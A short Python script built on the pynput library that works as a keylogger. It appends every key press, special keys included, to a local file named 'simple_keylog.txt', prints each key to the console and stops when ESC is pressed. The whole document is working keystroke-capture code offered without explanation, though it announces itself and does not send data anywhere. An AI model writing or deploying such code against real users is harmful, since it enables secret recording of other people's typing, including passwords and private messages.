from pynput import keyboard
def on_press(key):
    """Log each key press to file and print it."""
    with open("simple_keylog.txt", "a") as log_file:
        try:
            print(f"Key pressed: {key.char}")
            log_file.write(key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                print("Key pressed: SPACE")
                log_file.write(" ")
            elif key == keyboard.Key.enter:
                print("Key pressed: ENTER")
                log_file.write("\n")
            elif key == keyboard.Key.tab:
                print("Key pressed: TAB")
                log_file.write("\t")
            else:
                print(f"Special key: {key}")
                log_file.write(f"[{key}]")
def on_release(key):
    """Stop listener on ESC key."""
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False
print("Keylogger running... Press ESC to stop")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()